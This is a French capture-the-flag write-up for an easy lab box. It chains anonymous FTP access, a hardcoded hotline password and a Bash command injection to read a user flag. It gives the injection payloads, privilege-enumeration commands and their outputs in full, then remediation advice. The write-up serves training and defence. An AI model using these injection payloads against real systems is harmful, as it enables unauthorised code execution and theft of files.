# Batman's Secret

- **Catégorie :** pwn / injection
- **Difficulté :** easy
- **Cible :** `10.10.0.6` (gotham)
- **Objectif :** récupérer le `user.txt`

---

## Résumé de la chaîne d'exploitation

```text
Scan Nmap (Ports 21, 22, 3000 ouverts)
  └─> Accès FTP Anonyme  →  Récupération du script `alert.py`
        └─> Analyse du code source statique
              └─> Faille : mot de passe en dur + OS Command Injection
                    └─> Interaction Netcat (Port 3000)  →  Authentification validée
                          └─> Injection du payload avec redirection vers FTP
                                └─> Exécution en tant que 'bruce' 
                                      └─> Lecture de user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Énumération FTP (accès anonyme)
- Analyse de code source statique
- OS Command Injection (contournement de syntaxe Bash)

## Outils utilisés

`nmap`, `ftp`, `nc`, `cat`

---

## 1. Reconnaissance — scan Nmap

```bash
nmap -sC -sV 10.10.0.6
```

```text
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rwxr-xr-x    1 0        0            1115 Jul 23 13:42 alert.py
|_drwxrwxrwx    1 0        0            4096 Jul 23 13:42 logs [NSE: writeable]
22/tcp   open  ssh     OpenSSH 10.0p2 Debian
3000/tcp open  unknown
| fingerprint-strings: 
|       Gotham Hotline: Identify yourself.
```

**Analyse :** Le scan révèle trois portes d'entrée potentielles. Le service SSH (port 22) est robuste par défaut et ne sera utile qu'une fois des identifiants obtenus. Le service FTP (port 21) présente une vulnérabilité de configuration évidente : il autorise les connexions anonymes et expose un fichier script (`alert.py`) ainsi qu'un dossier inscriptible (`logs`). Le port 3000 héberge un service personnalisé interactif qui semble lié au script exposé.

---

## 2. Énumération FTP & Code source

### 2.1 Connexion anonyme et exfiltration

```bash
ftp 10.10.0.6
# Authentification en tant que 'anonymous'
get alert.py
```

```text
226 Transfer complete.
```

**Analyse :** L'accès anonyme nous permet de télécharger le code source de l'application tournant sur le port 3000. Le dossier `logs` étant inscriptible (droits `777`), il pourra servir de répertoire d'exfiltration pour y écrire les résultats de nos commandes futures.

### 2.2 Analyse du script (Hardcoded Credentials)

```bash
cat alert.py
```

```python
# Extrait pertinent :
    data = conn.recv(1024).strip().decode()
    if data == "G0th4mN33dsTh3B4t!":
        conn.send(b'Authorized signal. What is the emergency?\n$> ')
```

**Analyse :** L'analyse du code source révèle une mauvaise pratique majeure : le mot de passe d'authentification de la hotline est inscrit "en dur" (hardcoded). Cela nous donne un accès complet au service sur le port 3000. 

**Identifiants obtenus :** `Hotline` : `G0th4mN33dsTh3B4t!`

---

## 3. Identification de la vulnérabilité (OS Command Injection)

```python
# Extrait de code vulnérable dans alert.py :
    alert_text = conn.recv(1024).strip().decode()
    os.system("bash -c 'echo %s > /opt/hotline/logs/report.txt'" % alert_text)
```

**Analyse :** L'application est vulnérable à une injection de commandes. Le programme prend l'entrée de l'utilisateur (`alert_text`) et la concatène directement dans une commande système exécutée par Bash sans aucun filtrage (sanitization). Conceptuellement, si nous fournissons une entrée contenant des guillemets et des points-virgules, nous pouvons forcer Bash à terminer la commande `echo` prévue et à exécuter une commande malveillante à la suite.

---

## 4. Exploitation de la Command Injection

```bash
nc 10.10.0.6 3000
# Saisie du secret : G0th4mN33dsTh3B4t!
# Payload injecté à la demande d'urgence :
x'; id > /opt/hotline/logs/test.txt; echo '
```

```text
Authorized signal. What is the emergency?
$> x'; id > /opt/hotline/logs/test.txt; echo '
Alert received. Mobilizing Knightfall Protocol.
Batmobile deployed.
```

**Analyse :** En injectant ce payload, la commande exécutée par le serveur devient : `bash -c 'echo x'; id > /opt/hotline/logs/test.txt; echo ' > /opt/hotline/logs/report.txt'`. 
*   Le `x'` ferme le echo initial.
*   Le `;` termine l'instruction.
*   `id > /opt/hotline/logs/test.txt` exécute notre commande et écrit le résultat dans le dossier FTP accessible.
*   `; echo '` permet d'absorber proprement la fin de la ligne d'origine (`> /opt/hotline/logs/report.txt'`) pour éviter une erreur de syntaxe Bash.

Nous récupérons ensuite le fichier `test.txt` via notre accès FTP pour lire la sortie :

```bash
# Dans la session FTP :
cd logs
get test.txt
cat test.txt
```

```text
uid=1000(bruce) gid=1000(bruce) groups=1000(bruce)
```

**Identifiants obtenus (Contexte d'exécution) :** user : `bruce`

---

## 5. Énumération locale (Fausses pistes)

```bash
# Payload injecté via nc pour vérifier les vecteurs d'escalade :
x'; sudo -l > /opt/hotline/logs/enum.txt; find / -perm -4000 -type f 2>/dev/null >> /opt/hotline/logs/enum.txt; echo '
```

```text
(Résultats vides ou non pertinents dans enum.txt)
```

**Analyse :** Une fois l'exécution de code obtenue, nous avons tenté de trouver un chemin direct vers l'utilisateur `root` via les droits Sudo, les binaires SUID ou les Linux Capabilities. Bien que l'arbre des processus (`pstree`) montre que le script est lancé par `root` (qui utilise `sudo -u bruce`), le processus fils tourne bel et bien sous l'UID 1000. Les pistes classiques d'élévation de privilèges ne donnent rien d'exploitable immédiatement. Nous sécurisons donc en premier lieu le flag utilisateur.

> Leçon : Toujours valider ses accès et récupérer les flags accessibles avant de se lancer tête baissée dans la recherche d'une escalade de privilèges root complexe.

---

## 6. Récupération du flag

```bash
# Injection pour lire le flag et l'écrire dans le répertoire FTP
nc 10.10.0.6 3000
# ...
x'; cat /home/bruce/user.txt > /opt/hotline/logs/user.txt; echo '

# Dans la session FTP :
get user.txt
```

```text
<EPI{...}>
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Authentification en dur** : Ne jamais écrire de mots de passe ou de secrets cryptographiques directement dans le code source. Utiliser des variables d'environnement, des gestionnaires de secrets (Vault) ou une base de données sécurisée.
- **Injection de commandes (OS Command Injection)** : Proscrire l'utilisation de `os.system()` lorsque les commandes incluent des entrées utilisateurs. Privilégier les fonctions natives de Python (ici, utiliser `with open('/opt/hotline/logs/report.txt', 'w') as f: f.write(alert_text)`). Si l'appel système est inévitable, utiliser le module `subprocess` avec l'argument `shell=False` (par défaut) pour éviter l'évaluation des métacaractères du shell.
- **Permissions du serveur FTP** : Désactiver la connexion anonyme si elle n'est pas strictement nécessaire à une fonction publique, et revoir les droits d'écriture sur le dossier `logs` (777 est trop permissif).